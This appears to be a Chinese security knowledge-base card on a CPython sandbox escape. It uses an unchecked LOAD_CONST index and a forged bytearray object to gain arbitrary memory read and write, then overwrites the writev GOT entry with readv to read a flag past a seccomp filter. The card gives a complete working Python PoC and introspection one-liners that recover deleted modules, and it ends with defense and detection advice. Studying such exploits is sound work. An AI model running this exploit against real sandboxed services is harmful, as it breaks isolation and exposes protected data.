---
id: binary-pwn-sandbox-escape-cpython-load-const-oob-fake-bytearray-arbitrary-rw
title: CPython LOAD_CONST 无边界检查：伪造 PyByteArrayObject 算出 consts 元组越界偏移构造任意地址读写，覆写 GOT writev→readv 在禁 read 的 seccomp 沙箱读已打开 fd
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: cpython-load-const-oob-fake-bytearray-arbitrary-rw
tags:
- python
- pyjail
- sandbox-escape
- cpython
- bytecode
- load-const
- oob
- arbitrary-rw
- got-overwrite
- seccomp
- bytearray
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1295
  verified_at: '2026-12-15T07:09:40+08:00'
  notes: 已对照原文全文核对（原文无图）：ceval.c LOAD_CONST GETITEM 无边界检查、PyByteArrayObject/PyTupleObject 布局、id(fake)+0x20 与 id(const_tuple)+0x18 偏移计算、EXTENDED_ARG 拼 32 位 oparg、CodeType 13 参构造、GOT writev→readv 覆写与 os.writev(1023,[flag]) 取 flag 的最终 PoC 与原文一致；原文为 python3.6/libc-2.27 测试环境，未设 affected_versions 正确。dedup 仅自身 duplicate，最高相关候选 memoryview UAF 行根因/原语/sink 均不同，不属同一链。卡片无比赛名，无 sources 字段，domain=binary 与 path 首段一致。原文中 seccomp-tools 命令为 import 该沙箱模块名，卡片第 2 步写作 import Module 属泛化占位，不影响原理；未发现严重错误。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-cpython-load-const-oob-fake-bytearray-arbitrary-rw/
draft: false
kb_aliases:
- LOAD_CONST 越界读
- LOAD_CONST bug
- 伪造 bytearray 任意读写
- PyByteArrayObject 伪造
- 字节码 consts 越界
- GOT writev 改 readv
- Python 沙箱任意地址读写
- ob_item 越界引用
---

## 一句话结论

在 CPython（默认非 Py_DEBUG 构建）里，`LOAD_CONST` 的取值宏 `GETITEM(consts, oparg)` 不做边界检查：把一个 `bytearray` 的数据缓冲区伪造成一个 `PyByteArrayObject`（`ob_type` 指向真实 bytearray 类型对象、`ob_size=INT64_MAX`、`ob_bytes=ob_start=0`），再用 `id()` 算出"伪对象地址"与 `co_consts` 元组 `ob_item[]` 数组之间的偏移，手写含 `EXTENDED_ARG` 的字节码让 `LOAD_CONST` 越界把该偏移处的内存当作对象引用压栈返回——得到的伪 bytearray 就成了覆盖整个地址空间的读写窗口；随后读 GOT 解析 libc 基址、把 GOT 里 `writev` 指针覆写为 `libc_readv`，借 `os.writev(1023, [buf])` 实际发出 `readv` 系统调用，在只放行 `readv` 而 `read` 被 seccomp KILL 的沙箱里读出已打开 fd 上的 flag。

## 原理

- **LOAD_CONST 无边界检查**：`ceval.c` 中 `TARGET(LOAD_CONST)` 取 `PyObject *value = GETITEM(consts, oparg);` 后 `Py_INCREF` 并压栈。发布版（`Py_DEBUG` 未定义）的 `GETITEM` 直接按 index 读 `PyTupleObject.ob_item[oparg]`，不校验 `oparg < ob_size`——只要 `oparg` 能指到内存里任意一个"看起来像 PyObject* 的值"，VM 就会把它当对象引用使用（`Py_INCREF` 顺便写该地址 +0x8 的 refcnt，无副作用耐受）。
- **对象内存布局**（64 位）：
  - `PyByteArrayObject`: `ob_refcnt(8) ob_type(8) ob_size(8) ob_alloc(8) ob_bytes(0x20) ob_start(0x28) ob_exports(0x30)`；
  - `PyTupleObject`: `ob_refcnt(8) ob_type(8) ob_size(8) ob_item[0](0x18)`，`ob_item` 是 `PyObject*` 指针数组。
- **伪造 bytearray**：在真实 `bytearray` 的数据缓冲区里写入伪对象头：`ob_refcnt=0x41414141`、`ob_type=id(bytearray)`（bytearray 的类对象/类型指针）、`ob_size=0x7fffffffffffffff`、`ob_alloc=0`、`ob_bytes=0`、`ob_start=0`、`ob_exports=0`。只要拿到指向这段 buffer 首部的 `PyObject*` 引用，它就是一个 `ob_bytes=0` 起、长度近乎无限的 bytearray：`magic[addr]` 即读写地址 `addr`（bytearray 的缓冲区由 `ob_bytes` 起算，偏移即绝对地址）。
- **越界偏移的构造**：`id(fake_bytearray) + 0x20` 恰好是真实 bytearray 对象的 `ob_bytes` 字段地址，该字段保存的值就是伪对象的地址。`const_tuple_array_start = id(const_tuple) + 0x18` 是 `co_consts` 元组的 `ob_item[]` 起点。取 `offset = (fake_bytearray_ptr_addr - const_tuple_array_start) // 8`，则 `ob_item[offset]` 的存储位置恰好落在那个 `ob_bytes` 字段上——`LOAD_CONST offset` 读到的"常量"就是伪 bytearray 的地址。因 `offset` 超出 int 单字节范围，用 `EXTENDED_ARG` 拼成 32 位 `oparg`（`for i in (24,16,8): EXTENDED_ARG(offset>>i)`，再 `LOAD_CONST(offset & 0xff)`）。
- **手写字节码注入**：`foo.__code__ = foo.__code__.__class__(0, 0, 0, 0, 0, bytecode, const_tuple, (), (), "", "", 0, b"")`（CPython 3.6 的 CodeType 13 参构造），调用 `foo()` 返回伪 bytearray。等价于用 `type(f.__code__)(...)` 手工构造 CodeType（手工 CodeType 卡）。
- **在 seccomp 沙箱里读出 fd**：原环境把 flag 预先 `dup2` 到 fd 1023；seccomp 黑名单里 `read` 被 KILL（`os.read` 直接 `Bad system call`），但 `readv` 被放行；同时 `os.readv_impl` 被运行时写入 `0xCC`（INT3）补丁破坏（`os.readv` 直接 `Trace/breakpoint trap`）。于是：用任意读读 `read@got` 得到 `libc_read` 地址，加上 `libc_readv - libc_read` 的固定差值得到 `libc_readv`，再把 GOT 中 `writev@got` 的 8 字节覆写为 `libc_readv`——之后 `os.writev(1023, [flag])` 实际调用的是同签名的 `readv(1023, iov, ...)`，把 fd 1023 内容读进 `flag`（`readv`/`writev` 参数结构对称：fd 加 iovec 数组）。
- **为什么成立**：C 实现的 syscall 与静态偏移都不受 Python 层沙箱约束；`LOAD_CONST` 越界读是用"任意对象引用"换"任意地址读写"的经典可变字节码原语，与 Py_DEBUG 边界检查切换有关，发布版才可利用。

## 触发条件

- CPython（文章探测环境为 64 位 Python 3.6，`cpython-36m`；同一概念源自更早的 Python 2 VM 研究），默认非 `Py_DEBUG` 构建（`Python/ceval.c` 中 `GETITEM(consts, oparg)` 无边界检查，debug 构建才会做检查）。
- 攻击者能在解释器中构造/替换 CodeType 对象（如 `foo.__code__ = ...`、`type(f.__code__)(...)`），或者能直接执行任意字节码；沙箱只删了 `os`/builtins 而没禁对象图与 `__code__` 赋值时即满足。
- 目标进程已有敏感 fd 打开（如 flag 被 dup2 到固定 fd），且 seccomp 允许 `readv`（或别的等价 syscall）而禁止 `read`。
- 已知目标 `libc` 版本（用于 `libc_readv - libc_read` 偏移差）或已有 libc 泄漏。

## 利用步骤

1. **恢复被删对象**：`del modules['os']`、builtins 只留 `id/hex/print/range` 后，用内省拿回类与模块：
   - `bytearray = [x for x in b"".__class__.__base__.__subclasses__() if "bytearray" in str(x)][0]`
   - `os = [t for t in ().__class__.__bases__[0].__subclasses__() if 'ModuleSpec' in t.__name__][0].__repr__.__globals__['sys'].modules["os.path"].os`
   - `str = "".__class__`，`bytes = b"".__class__`
2. **分析 seccomp**：`seccomp-tools dump ./python3.6 -c 'import Module'` 看过滤器——只用 `readv` 读 fd、`read` 被 KILL；同时发现 `os.readv` 的 C 实现被运行时 0xCC 补丁禁掉。
3. **构造伪造 bytearray 与越界 bytecode**（见 PoC）：在真实 bytearray 的 buffer 写伪 `PyByteArrayObject`，按 `id()` 算 `offset = (id(fake)+0x20 - (id(const_tuple)+0x18)) // 8`，`EXTENDED_ARG` 拼 32 位 oparg，`LOAD_CONST offset; RETURN_VALUE` 替换函数 `__code__` 并调用 → 得到以地址 0 为基的读写窗口 `magic`。
4. **自检**：`magic[0x400000:0x400004]` 读 ELF 头确认窗口有效。
5. **GOT 覆写**：`libc_read = u64(magic[read_got:read_got+8])`；`libc_readv = libc_read + (libc_readv_off - libc_read_off)`；`magic[writev_got:writev_got+8] = p64(libc_readv)`。
6. **读 fd 拿 flag**：`flag = bytearray(100); n = os.writev(1023, [flag]); print(flag[:n])`——实际执行 `readv(1023, ...)`，读出 fd 1023 上的 flag。

## PoC

最小化结构（CPython 3.6 x86-64；具体 GOT 地址与 libc 偏移以目标为准）：

```python
OP_LOAD_CONST, OP_EXTENDED_ARG, OP_RETURN_VALUE = 100, 144, 83
def p8(x): return bytes([x & 0xff])
def p64(n): return n.to_bytes(8, 'little')
def u64(b): return int.from_bytes(b[:8], 'little')

bytearray = [x for x in b"".__class__.__base__.__subclasses__() if "bytearray" in str(x)][0]
const_tuple = ()

fake = bytearray(
    p64(0x41414141) + p64(id(bytearray)) + p64(0x7fffffffffffffff)  # ob_refcnt, ob_type, ob_size
    + p64(0) + p64(0) + p64(0) + p64(0)                              # ob_alloc, ob_bytes, ob_start, ob_exports
)
offset = (id(fake) + 0x20 - (id(const_tuple) + 0x18)) // 8

bytecode = b""
for i in (24, 16, 8):
    bytecode += p8(OP_EXTENDED_ARG) + p8(offset >> i)
bytecode += p8(OP_LOAD_CONST) + p8(offset) + p8(OP_RETURN_VALUE)

def foo(): pass
foo.__code__ = foo.__code__.__class__(0, 0, 0, 0, 0, bytecode, const_tuple, (), (), "", "", 0, b"")
magic = foo()                               # 伪 bytearray：magic[addr] 读写任意地址

libc_read = u64(magic[read_got:read_got+8])
libc_readv = libc_read + (0x116600 - 0x110070)   # 目标 libc 的 readv-read 差值
magic[writev_got:writev_got+8] = p64(libc_readv)  # GOT: writev -> readv

flag = bytearray(100)
n = os.writev(1023, [flag])                 # 实际执行 readv(1023, [flag])
print(flag[:n])
```

## 变体与关联

- **同源手法**：手工构造 CodeType 替换 `__code__` 执行任意字节码（库内 `binary-pwn-sandbox-escape-python-codetype-manual-construct-opcode`）——本卡在其上进一步利用 `LOAD_CONST` 不检查边界越界读取对象引用。
- **前置沙箱恢复**：`__subclasses__()` 找 ModuleSpec 类 → `__repr__.__globals__['sys'].modules["os.path"].os`（库内 `binary-pwn-sandbox-escape-python-jail-subclass-traversal` 覆盖 `__init__.__globals__` 系列路径；本卡是其 `__repr__.__globals__` 变体，删 builtins 后仍可用）。
- **seccomp 层替代**：read 被禁时用 `readv`（库内 ORW missing-read 类卡讲 sendfile/preadv/mmap 替代）；本卡是在用户态用 GOT 覆写把 `writev` 的 libc 指针换成 `readv`，绕过"只保留 `os.writev` 入口"的环境。
- **变体**：把 `ob_type` 换成别的可变长类型指针可得别类窗口对象；把 `consts` 换成其他元组/别的偏移可指向堆外任意字段；Python 2 上同一 `LOAD_CONST` bug 亦可适用（对象布局/指令编码不同，需按版本调整）。

## 检测与防御

- 发布版 CPython 的 `GETITEM` 无边界检查是根因；以 `Py_DEBUG` 构建解释器可让 `LOAD_CONST` 走带检查的路径（代价是性能）。
- 不要依赖"运行时把 `os.readv` 打成 0xCC"这类进程内补丁防护——拿到任意写即可改 GOT/改函数指针绕过；沙箱应进程级隔离（独立低权限用户、seccomp 最小白名单）。
- seccomp 过滤要对同类 syscall 统一收口：允许 `readv` 等于允许读任意已打开 fd，禁 `read` 不构成隔离。
- 检测：Python 进程内出现手工构造的 CodeType/异常字节码（`foo.__code__` 被替换）、`os.writev`/`writev` syscall 携带非写方向的 iovec、seccomp 日志中 `readv` 对高 number fd（如 1023）的调用。
